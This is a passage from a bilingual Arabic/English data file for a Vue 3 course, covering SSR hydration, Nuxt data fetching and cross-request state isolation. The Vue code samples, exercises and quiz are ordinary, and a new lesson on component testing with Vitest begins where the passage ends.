                "Runs (exact match)",
                "SSR-safe unique IDs for `<label>` and ARIA relationships",
              ],
            },
            {
              cellsAr: [
                "`Date.now()` / `Math.random()`",
                "قيمة وقت الخادم",
                "قيمة مختلفة في المتصفح",
                "لا تُستخدم مباشرة في القالب الأول؛ استخدم `onMounted` أو بيانات الخادم",
              ],
              cellsEn: [
                "`Date.now()` / `Math.random()`",
                "Server-time value",
                "Different client value",
                "Never evaluate in initial render; defer to `onMounted` or pass server state",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "جلب البيانات المتماثل في Nuxt (`useFetch` و`useState`) دون طلبات مزدوجة",
          en: "Isomorphic data fetching in Nuxt (`useFetch` & `useState`) without double fetches",
        },
        paragraphs: {
          ar: [
            "إذا استدعيت `fetch()` العادي داخل `<script setup>` في تطبيق SSR، فسيُنفَّذ الطلب مرة على الخادم ثم يُنفَّذ **مرة ثانية** على المتصفح أثناء الإماهة (Double Fetching)! يحل **Nuxt** هذه المشكلة عبر `useFetch` و`useAsyncData`: يجلب الخادم البيانات مرة واحدة، ويخزّن نتيجتها في حمولة الإماهة (Nuxt Payload) بمفتاح فريد، وعندما يفتح المتصفح الصفحة يقرأ النتيجة مباشرةً من الحمولة دون طلب شبكي مكرّر.",
            "كما يوفّر Nuxt الدالة **`useState('key', () => initialValue)`** كبديل آمن تمامًا لـ `ref` العام: فهي تعزل الحالة على مستوى كل طلب HTTP لمنع Cross-Request State Pollution وتنقل قيمتها تلقائيًا إلى المتصفح، مع خيار `pick` في `useFetch` لتقليص الحقول المُرسلة في الحمولة ومنع تسريب خصائص غير ضرورية.",
          ],
          en: [
            "Calling raw `fetch()` inside `<script setup>` in an SSR app causes **double fetching**: once on the server and again during client hydration. **Nuxt** solves this with `useFetch` and `useAsyncData`: the server fetches once, attaches the keyed result to the SSR payload, and client hydration reuses that payload with zero duplicate network request.",
            "Nuxt also offers **`useState('key', () => initial)`** as an SSR-safe replacement for global `ref`s—isolating state per HTTP request to prevent cross-request state pollution while syncing it to the client. Pairing `useFetch` with `pick` trims the serialized payload to only the fields the UI actually renders.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<!-- pages/courses/[slug].vue (Nuxt 3/4 + Vue 3.5+) -->
<script setup lang="ts">
interface CourseSummary {
  slug: string;
  title: string;
  level: string;
  publishedAtIso: string;
}

const route = useRoute();
const slug = computed(() => String(route.params.slug));

// Fetched once on SSR, serialized into payload, hydrated on client without double fetch
const { data: course, pending, error } = await useFetch<CourseSummary>(
  () => \`/api/v1/courses/\${encodeURIComponent(slug.value)}\`,
  {
    key: \`course-\${slug.value}\`,
    // Serialize only required fields into the HTML hydration payload
    pick: ["slug", "title", "level", "publishedAtIso"],
  },
);

// SSR-safe request-scoped shared state (replaces unsafe module-level ref)
const activeLocale = useState<"ar" | "en">("ui-locale", () => "ar");

// Explicit locale + UTC timezone avoids server/client formatting mismatch
const formattedDate = computed(() => {
  if (!course.value) return "";
  return new Intl.DateTimeFormat(activeLocale.value === "ar" ? "ar-SA" : "en-US", {
    dateStyle: "medium",
    timeZone: "UTC",
  }).format(new Date(course.value.publishedAtIso));
});
</script>

<template>
  <article v-if="course">
    <h1>{{ course.title }}</h1>
    <p>Level: {{ course.level }}</p>
    <time :datetime="course.publishedAtIso">{{ formattedDate }}</time>
  </article>
  <p v-else-if="pending">Loading course...</p>
  <p v-else-if="error" role="alert">Unable to load course details.</p>
</template>`,
          explanation: {
            ar: "يمنع `useFetch` الجلب المزدوج، ويقلّل `pick` حجم الحمولة، ويعزل `useState` الحالة لكل طلب، بينما يوحّد `timeZone: 'UTC'` تنسيق التاريخ بين الخادم والمتصفح.",
            en: "`useFetch` eliminates double fetching, `pick` minimizes serialized payload exposure, `useState` isolates per-request state, and explicit `timeZone: 'UTC'` guarantees identical server/client date output.",
          },
          expectedOutput:
            "Server renders full course markup and formatted UTC date once; browser hydrates seamlessly from payload with zero duplicate `/api/v1/courses/...` request.",
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "إطلاق `setInterval` أو مستمعي أحداث داخل `setup()` في تطبيق SSR",
          en: "Starting `setInterval` or global listeners inside `setup()` in SSR",
        },
        body: {
          ar: "لأن `onUnmounted()` لا يُستدعى أبدًا على خادم SSR، فإن أي `setInterval()` أو اشتراك يُنشأ مباشرةً في `setup()` سيبقى حيًا إلى الأبد في ذاكرة خادم Node.js بعد انتهاء الطلب، ما يسبب تسريب ذاكرة (Memory Leak) ينتهي بانهيار الخادم! أنشئ المؤقتات والمستمعين دائمًا داخل `onMounted()` ونظّفها داخل `onUnmounted()`.",
          en: "Because `onUnmounted()` never runs on the SSR server, calling `setInterval()` or subscribing to global streams directly in `setup()` leaks timers indefinitely in Node.js memory until the server crashes. Always register timers and listeners inside `onMounted()` and clean them up in `onUnmounted()`.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "تداخل HTML غير صالح (مثل `<div>` داخل `<p>`) يسبّب خطأ Hydration غامضًا",
          en: "Invalid HTML nesting (such as `<div>` inside `<p>`) causing mysterious hydration mismatches",
        },
        body: {
          ar: "متصفحات الويب تُصلح تلقائيًا شيفرة HTML غير الصالحة (تُغلق `<p>` قبل `<div>` أو تضيف `<tbody>` داخل `<table>`) أثناء التحليل. عندها يجد Vue بنية DOM مختلفة عما ولّده القالب فتظهر تحذيرات Hydration Mismatch يصعب تعقّبها. التزم ببنية HTML دلالية صالحة دائمًا واكتب `<tbody>` صراحةً في الجداول.",
          en: "Browsers auto-repair invalid HTML (closing `<p>` before a nested `<div>` or injecting `<tbody>` inside `<table>`). Vue then compares its Virtual DOM against the repaired DOM and triggers hard-to-debug hydration mismatches. Always author valid HTML nesting and include explicit `<tbody>` tags.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: إصلاح مكوّن يعاني من أخطاء Hydration وتسريب ذاكرة في SSR",
          en: "Exercise 1: Fix a component with SSR hydration mismatches and server memory leaks",
        },
        prompt: {
          ar: "المكوّن التالي يولّد `id` باستخدام `Math.random()`، ويقرأ `localStorage.getItem('theme')` مباشرةً في `setup()`، ويشغّل `setInterval` في `setup()` لعرض الساعة الحالية. أعد كتابته ليصبح متوافقًا 100% مع SSR في Vue 3.5+ دون أي أخطاء إماهة أو تسريب على الخادم.",
          en: "A buggy component generates an input `id` via `Math.random()`, reads `localStorage.getItem('theme')` directly in `setup()`, and starts a `setInterval` clock in `setup()`. Refactor it for 100% Vue 3.5+ SSR and hydration safety with proper cleanup.",
        },
        requirements: {
          ar: [
            "استبدل `Math.random()` بخطاف `useId()` من Vue 3.5+.",
            "أعطِ `theme` و`currentTime` قيمًا ابتدائية حتمية تطابق الخادم والعميل.",
            "انقل قراءة `localStorage` وتشغيل `setInterval` إلى `onMounted()` وأوقِف المؤقت في `onUnmounted()`.",
          ],
          en: [
            "Replace `Math.random()` with Vue 3.5+'s `useId()`.",
            "Initialize `theme` and `currentTime` with deterministic SSR-safe defaults.",
            "Move `localStorage` access and `setInterval` into `onMounted()`, clearing the interval in `onUnmounted()`.",
          ],
        },
        hint: {
          ar: "احفظ معرّف المؤقت `ReturnType<typeof setInterval> | null` في متغير عادي داخل `<script setup>` (لا يحتاج أن يكون تفاعليًا) ثم مرّره إلى `clearInterval` داخل `onUnmounted`.",
          en: "Store the interval handle as a plain `ReturnType<typeof setInterval> | null` variable and clear it in `onUnmounted`.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { onMounted, onUnmounted, ref, useId } from "vue";

const noteId = useId();
const theme = ref<"light" | "dark">("light");
const currentTime = ref<string>("--:--:--");

let timerId: ReturnType<typeof setInterval> | null = null;

function formatNow(): string {
  return new Intl.DateTimeFormat("en-GB", {
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
  }).format(new Date());
}

onMounted(() => {
  const saved = window.localStorage.getItem("theme");
  if (saved === "light" || saved === "dark") {
    theme.value = saved;
  }

  currentTime.value = formatNow();
  timerId = setInterval(() => {
    currentTime.value = formatNow();
  }, 1000);
});

onUnmounted(() => {
  if (timerId !== null) {
    clearInterval(timerId);
    timerId = null;
  }
});
</script>

<template>
  <section :data-theme="theme">
    <p>Time: {{ currentTime }}</p>
    <label :for="noteId">Quick Note</label>
    <input :id="noteId" type="text" />
  </section>
</template>`,
          explanation: {
            ar: "يزيل الحل جميع مصادر عدم التطابق بين الخادم والعميل بفضل `useId()` والقيم الأولية الحتمية، ويمنع تسريب المؤقتات على خادم Node.js بحصر `setInterval` داخل `onMounted`/`onUnmounted`.",
            en: "Eliminates every SSR mismatch via `useId()` and deterministic defaults, and guarantees zero server timer leaks by confining `setInterval` to browser-only lifecycle hooks.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: القضاء على تلوّث الحالة عبر الطلبات (Cross-Request State Pollution)",
          en: "Exercise 2: Eliminate Cross-Request State Pollution in an SSR entry",
        },
        prompt: {
          ar: "اكتشف فريقك ثغرة خطيرة في تطبيق Vue SSR حيث يظهر اسم مستخدم آخر لبعض الزوار لأن ملف `server-store.ts` كان يصدّر `const sessionPinia = createPinia()` ككائن مفرد على مستوى الوحدة. اكتب دالة مصنع `createRequestContext()` مع معالج `handleSsrRequest(url, userHeader)` ينشئ مثيل تطبيق وPinia معزولين لكل طلب ولا يسرّب أي حقل خاص (`internalToken`) إلى الحمولة العامة.",
          en: "Your team discovered a cross-user leak in a Vue SSR app because `server-store.ts` exported a module-level singleton `createPinia()`. Write a `createRequestContext()` factory and `handleSsrRequest(url, safeUserDisplayName)` that isolates app/Pinia instances per request and strips sensitive fields (`internalToken`) from serialized client state.",
        },
        requirements: {
          ar: [
            "أنشئ مثيل `createSSRApp` ومثيل `createPinia()` جديدين داخل الدالة لكل طلب.",
            "لا تحتفظ بأي متغير حالة مستخدم على مستوى الوحدة (Module Scope).",
            "ابنِ كائن `clientPayload` انتقائيًا (Allowlist) يستبعد `internalToken` قبل إرساله للعميل.",
          ],
          en: [
            "Instantiate a fresh `createSSRApp` and `createPinia()` inside the factory on every request.",
            "Keep zero user-state references at module scope.",
            "Construct `clientPayload` via an explicit allowlist excluding `internalToken` before serialization.",
          ],
        },
        hint: {
          ar: "عند تسلسل الحالة من الخادم للمتصفح، اختر الحقول العامة صراحةً (Allowlist) بدل حذف الحقول السرية (Denylist) حتى لا يتسرّب حقل حساس جديد يُضاف لاحقًا.",
          en: "Always build the serialized client payload with an explicit field allowlist rather than a denylist so newly added sensitive fields can never leak accidentally.",
        },
        solution: {
          language: "typescript",
          code: `import { createSSRApp, defineComponent } from "vue";
import { createPinia, defineStore } from "pinia";
import { renderToString } from "vue/server-renderer";

interface SessionState {
  displayName: string;
  role: "student" | "instructor";
  internalToken: string | null; // Server-only secret — NEVER serialize to HTML
}

const useSessionStore = defineStore("session", {
  state: (): SessionState => ({
    displayName: "Guest",
    role: "student",
    internalToken: null,
  }),
});

const PageShell = defineComponent({
  setup() {
    const session = useSessionStore();
    return { session };
  },
  template: "<main><h1>Welcome, {{ session.displayName }}</h1></main>",
});

export function createRequestContext() {
  const app = createSSRApp(PageShell);
  const pinia = createPinia();
  app.use(pinia);
  return { app, pinia };
}

export async function handleSsrRequest(displayName: string, internalToken: string) {
  const { app, pinia } = createRequestContext();
  const session = useSessionStore(pinia);
  session.displayName = displayName;
  session.internalToken = internalToken;

  const html = await renderToString(app);

  // Explicit allowlist: internalToken is never included in the HTML payload
  const clientPayload = {
    session: {
      displayName: session.displayName,
      role: session.role,
    },
  };

  return { html, clientPayload };
}`,
          explanation: {
            ar: "يُنشئ `createRequestContext()` حاوية معزولة لكل طلب HTTP، وتضمن القائمة البيضاء في `clientPayload` عدم خروج `internalToken` إلى المتصفح أبدًا.",
            en: "`createRequestContext()` isolates every request's Vue and Pinia instances, while the explicit allowlist in `clientPayload` guarantees `internalToken` never reaches the browser HTML.",
          },
        },
      },
    ],
    takeawaysAr: [
      "يحسّن SSR زمن عرض المحتوى وSEO بتصيير HTML على الخادم، ثم يربطه Vue بالتفاعلية في المتصفح عبر عملية Hydration.",
      "أنشئ دائمًا مثيلًا جديدًا من التطبيق والموجّه وPinia لكل طلب HTTP لمنع ثغرة Cross-Request State Pollution الخطيرة.",
      "خطافات `onMounted` و`onUnmounted` لا تعمل على الخادم؛ ضع فيها كل ما يتعلق بـ `window` و`localStorage` والمؤقتات.",
      "استخدم `useId()` (Vue 3.5+) و`<ClientOnly>` والتنسيق الصريح للتواريخ لتفادي أخطاء Hydration Mismatch.",
      "في Nuxt، استخدم `useFetch` / `useAsyncData` و`useState` لتجنب الطلبات المزدوجة وعزل الحالة لكل طلب مع تسلسل الحقول العامة فقط.",
    ],
    takeawaysEn: [
      "SSR improves time-to-content and SEO by rendering HTML on the server and activating it on the client via hydration.",
      "Always create fresh app, router, and Pinia instances per HTTP request to prevent Cross-Request State Pollution.",
      "`onMounted` and `onUnmounted` are browser-only; place `window`, `localStorage`, and timers strictly inside them.",
      "Use Vue 3.5's `useId()`, `<ClientOnly>`, and explicit locale/timezone formatting to avoid hydration mismatches.",
      "In Nuxt, rely on `useFetch`/`useAsyncData` and `useState` to prevent double fetches and isolate request state while serializing only public fields.",
    ],
    glossary: [
      {
        term: "Hydration (الإماهة)",
        definition: {
          ar: "العملية التي يربط بها Vue في المتصفح الـ HTML المُصيّر مسبقًا من الخادم بشجرة الـ Virtual DOM ومستمعي الأحداث دون إعادة بناء العقد.",
          en: "The client-side process where Vue attaches reactivity and event listeners to pre-rendered server HTML without recreating DOM nodes.",
        },
      },
      {
        term: "Hydration Mismatch",
        definition: {
          ar: "تعارض بين شجرة الـ HTML التي أنتجها الخادم والشجرة التي يتوقعها المتصفح في التصيير الأول، وينتج غالبًا عن قيم غير حتمية أو واجهات متصفح.",
          en: "A divergence between server-rendered HTML and the client's first Virtual DOM render, usually caused by nondeterministic or browser-only logic.",
        },
      },
      {
        term: "Cross-Request State Pollution (CSRP)",
        definition: {
          ar: "ثغرة تسريب بيانات في SSR تحدث عند مشاركة حالة تفاعلية أو متجر مفرد (Singleton) على مستوى الوحدة بين طلبات مستخدمين مختلفين.",
          en: "An SSR security bug where module-level singleton state leaks one user's private data into another concurrent user's rendered response.",
        },
      },
      {
        term: "`useId()`",
        definition: {
          ar: "خطاف مدمج في Vue 3.5+ يولّد معرّفات فريدة وحتمية متطابقة بين الخادم والعميل لربط عناصر النماذج وسمات ARIA بأمان.",
          en: "A Vue 3.5+ built-in composable generating deterministic, SSR-consistent unique IDs for form labels and ARIA attributes.",
        },
      },
      {
        term: "`<ClientOnly>`",
        definition: {
          ar: "مكوّن غلاف يؤجّل تصيير المكوّنات المعتمدة على المتصفح لما بعد الإماهة ويعرض فتحة `#fallback` مطابقة أثناء SSR.",
          en: "A wrapper component that skips server rendering for browser-only widgets and renders a hydration-safe `#fallback` slot instead.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { computed, onMounted, ref, useId } from "vue";

const { serverTimestampIso } = defineProps<{
  serverTimestampIso: string;
}>();

// Deterministic across SSR and browser hydration (Vue 3.5+)
const searchId = useId();
const browserTimezone = ref<string>("UTC");
const isHydrated = ref(false);

// Explicit UTC formatting matches on both server and client
const publishedUtc = computed(() =>
  new Intl.DateTimeFormat("en-US", {
    dateStyle: "medium",
    timeStyle: "short",
    timeZone: "UTC",
  }).format(new Date(serverTimestampIso)),
);

// Browser-only APIs run safely after hydration completes
onMounted(() => {
  browserTimezone.value = Intl.DateTimeFormat().resolvedOptions().timeZone;
  isHydrated.value = true;
});
</script>

<template>
  <section class="ssr-article">
    <p>Published (UTC): {{ publishedUtc }}</p>
    <p>Detected timezone: {{ browserTimezone }}</p>

    <label :for="searchId">Search article</label>
    <input :id="searchId" type="search" />

    <div v-if="isHydrated" class="client-widget">Interactive browser controls ready</div>
    <div v-else class="client-skeleton">Loading controls...</div>
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "ما السبب الأخطر لمنع تعريف مثيل Pinia أو `ref` لبيانات المستخدم على مستوى الوحدة (Module Singleton) في تطبيق Vue SSR؟",
        questionEn:
          "Why must you never store user-specific Pinia stores or `ref` state as module-level singletons in a Vue SSR server?",
        optionsAr: [
          "لأن Node.js لا يدعم استيراد وحدات ES Modules",
          "لأن ذلك يسبب تلوّث الحالة عبر الطلبات (Cross-Request State Pollution) فيتسرّب محتوى مستخدم إلى استجابة HTML لمستخدم آخر",
          "لأن `createPinia()` يعمل فقط داخل المتصفح ولا يعمل على الخادم",
          "لأنه يمنع Vite من ضغط ملفات CSS",
        ],
        optionsEn: [
          "Because Node.js does not support ES Modules",
          "It causes Cross-Request State Pollution, leaking one user's private state into another concurrent user's HTML response",
          "Because `createPinia()` can only execute in a browser environment",
          "Because it disables Vite CSS minification",
        ],
        answer: 1,
        explanationAr:
          "تشترك جميع الطلبات الواردة في ذاكرة عملية Node.js واحدة؛ لذلك فإن أي حالة تفاعلية مفردة على مستوى الوحدة ستُشارك وتُسرَّب بين المستخدمين المتزامنين.",
        explanationEn:
          "All concurrent requests share the same Node.js module memory; a singleton store or ref leaks one visitor's data directly into another visitor's rendered HTML.",
      },
      {
        questionAr:
          "أي من الخطافات التالية يعمل **في المتصفح فقط** ولا يُستدعى أبدًا أثناء التصيير على خادم SSR؟",
        questionEn:
          "Which of the following hooks executes **only in the browser** and never runs during SSR on the server?",
        optionsAr: [
          "`setup()`",
          "`onServerPrefetch()`",
          "`onMounted()`",
          "`computed()` عند قراءته في القالب",
        ],
        optionsEn: [
          "`setup()`",
          "`onServerPrefetch()`",
          "`onMounted()`",
          "`computed()` evaluated during template render",
        ],
        answer: 2,
        explanationAr:
          "لا يوجد DOM فعلي على الخادم، لذا لا تُنفَّذ `onMounted` و`onBeforeMount` و`onUpdated` و`onUnmounted` إلا في المتصفح، مما يجعل `onMounted` المكان الآمن لـ `window` والمؤقتات.",
        explanationEn:
          "There is no real DOM on the server, so `onMounted` (along with `onBeforeMount`, `onUpdated`, and `onUnmounted`) runs strictly in the browser.",
      },
      {
        questionAr:
          "ما الحل المدمج في Vue 3.5+ لتوليد معرّفات فريدة لربط `<label :for>` و`<input :id>` دون إحداث Hydration Mismatch؟",
        questionEn:
          "What built-in Vue 3.5+ API generates unique IDs for `<label :for>` and `<input :id>` without causing hydration mismatches?",
        optionsAr: [
          "`Math.random().toString(36)`",
          "`Date.now()`",
          "`useId()`",
          "`window.crypto.randomUUID()` داخل القالب",
        ],
        optionsEn: [
          "`Math.random().toString(36)`",
          "`Date.now()`",
          "`useId()`",
          "`window.crypto.randomUUID()` called in the template",
        ],
        answer: 2,
        explanationAr:
          "يولّد `useId()` معرّفًا حتميًا متطابقًا تمامًا بين تصيير الخادم وعملية الإماهة في المتصفح.",
        explanationEn:
          "`useId()` produces deterministic IDs that match identically between server rendering and client hydration.",
      },
      {
        questionAr:
          "كيف يتجنب `useFetch` في Nuxt إرسال نفس طلب الـ API مرتين (مرة على الخادم ومرة عند الإماهة في المتصفح)؟",
        questionEn:
          "How does Nuxt's `useFetch` prevent issuing the same API request twice (once on SSR and again during client hydration)?",
        optionsAr: [
          "يعطّل جلب البيانات على الخادم ويجلبها في المتصفح فقط",
          "يسلسل نتيجة الطلب المُنفّذ على الخادم ضمن حمولة الإماهة (SSR Payload) ويعيد المتصفح استخدامها مباشرةً عبر مفتاحها",
          "يخزّن الاستجابة داخل `localStorage` على الخادم",
          "يحوّل جميع الطلبات إلى WebSockets تلقائيًا",
        ],
        optionsEn: [
          "It disables server fetching and fetches only on the client",
          "It serializes the server-fetched response into the SSR payload under a unique key so client hydration reuses it without refetching",
          "It caches the response in `localStorage` on the server",
          "It converts all HTTP calls into WebSockets automatically",
        ],
        answer: 1,
        explanationAr:
          "يُرفق Nuxt نتيجة `useFetch` في حمولة الصفحة (Payload) عند التصيير على الخادم، فيقرؤها العميل فورًا عند الإماهة دون إرسال طلب HTTP مكرّر.",
        explanationEn:
          "Nuxt embeds the keyed `useFetch` result into the HTML hydration payload so the browser hydrates directly from it instead of triggering a duplicate network request.",
      },
    ],
  },
  {
    slug: "vue-testing-vitest-test-utils",
    titleAr: "اختبار مكوّنات Vue بـ`Vitest` و`Vue Test Utils`",
    titleEn: "Testing Vue components with Vitest and Vue Test Utils",
    summaryAr:
      "بناء استراتيجية اختبار موثوقة وسريعة لتطبيقات Vue 3 (3.5+) باستخدام Vitest وVue Test Utils: تركيب المكوّنات بـ `mount`، انتظار التحديثات غير المتزامنة بـ `flushPromises`، كتابة اختبارات تركّز على السلوك المرئي للمستخدم والأدوار الدلالية للوصولية (Accessible Roles) بدل تفاصيل التنفيذ الهشّة، التحقق من الأحداث المنبعثة (`emitted()`), عزل متاجر Pinia بين الاختبارات، ومحاكاة حدود الشبكة (HTTP Boundaries) بنظافة دون تسريب أسرار في بيانات الاختبار.",
    summaryEn:
      "Building a fast, trustworthy testing suite for Vue 3 (3.5+) applications with Vitest and Vue Test Utils: mounting components with `mount`, synchronizing async updates via `flushPromises`, testing user-visible behavior and accessible roles instead of brittle internals, asserting emitted events (`emitted()`), isolating Pinia stores per test, and mocking HTTP boundaries cleanly without leaking secrets or PII into fixtures.",
    duration: "110 دقيقة",
    source: "https://vuejs.org/guide/scaling-up/testing.html",
    prerequisitesAr: [
      "إتقان كتابة مكوّنات Vue 3 بـ `<script setup lang=\"ts\">` مع `defineProps` و`defineEmits` وPinia.",
      "فهم البرمجة غير المتزامنة في TypeScript (`async`/`await` و`Promise`) وأساسيات Vite.",
    ],
    prerequisitesEn: [
      "Fluency authoring Vue 3 `<script setup lang=\"ts\">` components with `defineProps`, `defineEmits`, and Pinia stores.",
      "Solid grasp of TypeScript `async`/`await`, Promises, and Vite project setup.",
    ],
    objectivesAr: [
      "إعداد وتشغيل اختبارات مكوّنات Vue 3 باستخدام `Vitest` و`@vue/test-utils` مع بيئة DOM خفيفة (`happy-dom` أو `jsdom`).",
      "اختبار المكوّنات من منظور المستخدم (السلوك الظاهر، أدوار ARIA، والتسميات، والأحداث المنبعثة `emitted()`) وتجنّب ربط الاختبارات بالبنية الداخلية الهشّة.",
      "معالجة تحديثات الـ DOM غير المتزامنة والطلبات الافتراضية بدقة باستخدام `await trigger(...)` و`nextTick` و`flushPromises()`.",
      "كتابة اختبارات وحدة معزولة لمتاجر Pinia ومكوّنات تعتمد على Pinia عبر `setActivePinia(createPinia())` و`createTestingPinia` دون تسريب حالة بين الاختبارات.",
      "محاكاة حدود الـ HTTP (مثل عميل الـ API أو `vi.spyOn(globalThis, 'fetch')` أو MSW) بوضوح، وضمان خلوّ ملفات الاختبار والـ snapshots من أي أسرار أو بيانات شخصية حقيقية.",
    ],
    objectivesEn: [
      "Configure and run Vue 3 component tests using `Vitest` and `@vue/test-utils` with a fast DOM environment (`happy-dom` or `jsdom`).",
      "Test user-visible behavior, accessible ARIA roles/labels, and emitted events (`emitted()`) while avoiding brittle assertions on internal state.",
      "Coordinate asynchronous DOM updates and mocked promises reliably with `await trigger(...)`, `nextTick`, and `flushPromises()`.",
      "Author isolated Pinia store and connected-component tests using `setActivePinia(createPinia())` and `createTestingPinia` with zero cross-test state leakage.",
      "Mock HTTP boundaries cleanly (typed API clients, `vi.spyOn`, or MSW) while keeping test fixtures free of real credentials or PII.",
    ],
    explanationAr: [
      "يمنحك الاختبار الآلي شبكة أمان حقيقية تتيح لك تطوير المكوّنات وإعادة هيكلتها بثقة دون خوف من كسر شاشات تعمل في الإنتاج. في منظومة Vue 3 الحديثة يُعدّ **Vitest** مشغّل الاختبارات الرسمي الموصى به لأنه يشارك Vite نفس الإعدادات (`vite.config.ts`) والمحوّلات والأسماء المستعارة (`@/`), مما يجعله أسرع بكثير من الأدوات التقليدية مع دعم فوري لـ TypeScript وES Modules.",
      "لتركيب مكوّنات Vue والتفاعل معها داخل الاختبار نستخدم **Vue Test Utils (`@vue/test-utils`)** (وغالبًا بجانب Testing Library لانتقاء العناصر وفق الوصولية). المبدأ الذهبي في اختبار الواجهات هو **اختبار العقد العام للمكوّن وليس تفاصيله الداخلية (Test Behavior, Not Implementation)**: اختبر ما يمرّره المستخدم أو الأب (`props` و`slots` ونقرات وإدخالات) وما يلاحظه المستخدم أو الأب (النص المعروض، حالة التعطيل، رسائل `role=\"alert\"`، والأحداث المنبعثة عبر `wrapper.emitted()`). تجنّب قراءة `wrapper.vm.internalRef` لأنه يجعل الاختبار ينكسر مع كل إعادة هيكلة حتى لو بقي السلوك صحيحًا.",
      "تُحدّث Vue الـ DOM بشكل **غير متزامن (Asynchronous DOM Updates)** لتجميع التغييرات داخل Microtask واحدة؛ لذلك يجب انتظار نتائج التفاعلات مثل `await wrapper.find('button').trigger('click')` أو `await input.setValue('...')`. وعندما ينفّذ المكوّن طلبات شبكة غير متزامنة داخل `onMounted` أو معالج إرسال نموذج، نستخدم **`await flushPromises()`** من `@vue/test-utils` لضمان اكتمال جميع الـ Promises المُعلّقة وإعادة تصيير القالب قبل فحص النتيجة.",
      "في التطبيقات الحقيقية تعتمد المكوّنات على متاجر Pinia وعلى طلبات HTTP. نجاح الاختبارات هنا يرتكز على **العزل التام (Test Isolation)**: أنشئ مثيل Pinia جديدًا في `beforeEach`، وأعِد تعيين المحاكيات (`vi.restoreAllMocks()`) في `afterEach`، وحاكِ عند **حدود الشبكة (HTTP Boundary)** فقط (مثل طبقة الخدمة أو MSW أو `fetch`) حتى تختبر تدفق المكوّن الكامل بما في ذلك حالات التحميل والأخطاء (`401`/`500`) والنجاح.",
    ],
    explanationEn: [
      "Automated testing provides the safety net required to refactor Vue 3 components confidently without introducing regressions. **Vitest** is the officially recommended test runner in the Vue ecosystem because it reuses `vite.config.ts` path aliases and SFC compilation out of the box, delivering near-instant TypeScript and ES Module feedback.",
      "To mount and interact with components in tests, Vue provides **Vue Test Utils (`@vue/test-utils`)** (often paired with accessible DOM queries). The guiding principle is **test public behavior, not private implementation**: interact through props, slots, keyboard/click events, and accessible elements, then assert user-visible DOM output (`role=\"alert\"`, text, disabled states) and emitted events (`wrapper.emitted()`). Reading internal refs via `wrapper.vm` couples tests to private variable names and breaks on harmless refactors.",
      "Because Vue batches DOM updates **asynchronously** in a microtask queue, interactions like `trigger('click')` and `setValue(...)` return Promises that must be `await`ed. When a component performs async network calls inside `onMounted` or form handlers, calling **`await flushPromises()`** drains all resolved Promises and Vue DOM updates deterministically before assertions run.",
      "Production components also integrate with Pinia stores and HTTP APIs. Reliable test suites enforce strict **isolation**: instantiate a fresh Pinia instance in `beforeEach`, restore spies with `vi.restoreAllMocks()` in `afterEach`, and mock strictly at the **HTTP boundary** (service module, `fetch`, or MSW) so loading, error, and success states are exercised realistically.",
    ],
    sections: [
      {
        title: {
          ar: "اختبار السلوك المرئي والأحداث المنبعثة باستخدام `mount` و`emitted()`",
          en: "Testing user-visible behavior and emitted events with `mount` and `emitted()`",
        },
        paragraphs: {
          ar: [
            "يُفضَّل استخدام `mount()` الكامل في معظم اختبارات المكوّنات بدل `shallowMount()` لأن `mount()` يتحقق من تكامل المكوّن مع أبنائه المباشرين ويقترب أكثر من تجربة المستخدم الفعلية (مع إمكانية استبدال مكوّن ثقيل واحد فقط عبر `global.stubs` عند الضرورة). اختر العناصر داخل الاختبار عبر سماتها الدلالية (مثل `button[type=\"submit\"]` أو `role=\"alert\"` أو `aria-label`) لا عبر أسماء أصناف CSS الجمالية التي تتغير كثيرًا.",
            "للتحقق من تواصل المكوّن الابن مع أبيه، اقرأ `wrapper.emitted('submit-enrollment')`؛ تُرجع هذه الدالة مصفوفة من الاستدعاءات بحيث يحتوي كل عنصر على معاملات ذلك الاستدعاء. بهذه الطريقة تختبر العقد العام للمكوّن (`props` + DOM + `emits`) باستقرار كامل.",
          ],
          en: [
            "Prefer full `mount()` over `shallowMount()` by default: `mount()` verifies realistic parent-child integration (you can still stub an individual heavy child via `global.stubs` when needed). Query elements via semantic roles, labels, or stable attributes (`role=\"alert\"`, `aria-label`, `button[type=\"submit\"]`) rather than volatile styling class names.",
            "To verify child-to-parent communication, inspect `wrapper.emitted('event-name')`, which returns an array of emitted argument tuples. Combining user interactions, accessible DOM assertions, and `emitted()` verifies the full public contract of a component.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/components/__tests__/EnrollmentForm.spec.ts
import { describe, expect, it } from "vitest";
import { mount } from "@vue/test-utils";
import EnrollmentForm from "@/components/EnrollmentForm.vue";

describe("EnrollmentForm", () => {
  it("shows an accessible validation alert and blocks emit for invalid email", async () => {
    const wrapper = mount(EnrollmentForm, {
      props: { courseSlug: "vue-3-mastery" },
    });

    await wrapper.get('input[type="email"]').setValue("not-an-email");
    await wrapper.get("form").trigger("submit");

    const alert = wrapper.get('[role="alert"]');
    expect(alert.text()).toContain("valid email");
    expect(wrapper.emitted("enroll")).toBeUndefined();
  });

  it("emits typed enroll payload when submitted with a valid email", async () => {
    const wrapper = mount(EnrollmentForm, {
      props: { courseSlug: "vue-3-mastery" },
    });

    await wrapper.get('input[type="email"]').setValue("student@example.edu");
    await wrapper.get("form").trigger("submit");

    const events = wrapper.emitted("enroll");
    expect(events).toHaveLength(1);
    expect(events?.[0]).toEqual([
      { courseSlug: "vue-3-mastery", email: "student@example.edu" },
    ]);
  });
});`,
          explanation: {
            ar: "يختبر المثال سلوك النموذج بالكامل كما يراه المستخدم (تنبيه `role=\"alert\"` عند البريد غير الصالح، ثم انبعاث الحدث `enroll` بحمولة صحيحة عند الإدخال السليم) دون لمس أي متغير داخلي.",
            en: "Exercises both invalid and valid form flows through semantic queries (`input[type=\"email\"]`, `[role=\"alert\"]`) and asserts the emitted event tuple without touching private component internals.",
          },
          expectedOutput:
            "Vitest passes 2/2 specs in ~25ms verifying accessible error feedback and typed `enroll` emission.",
        },
      },
      {
        title: {
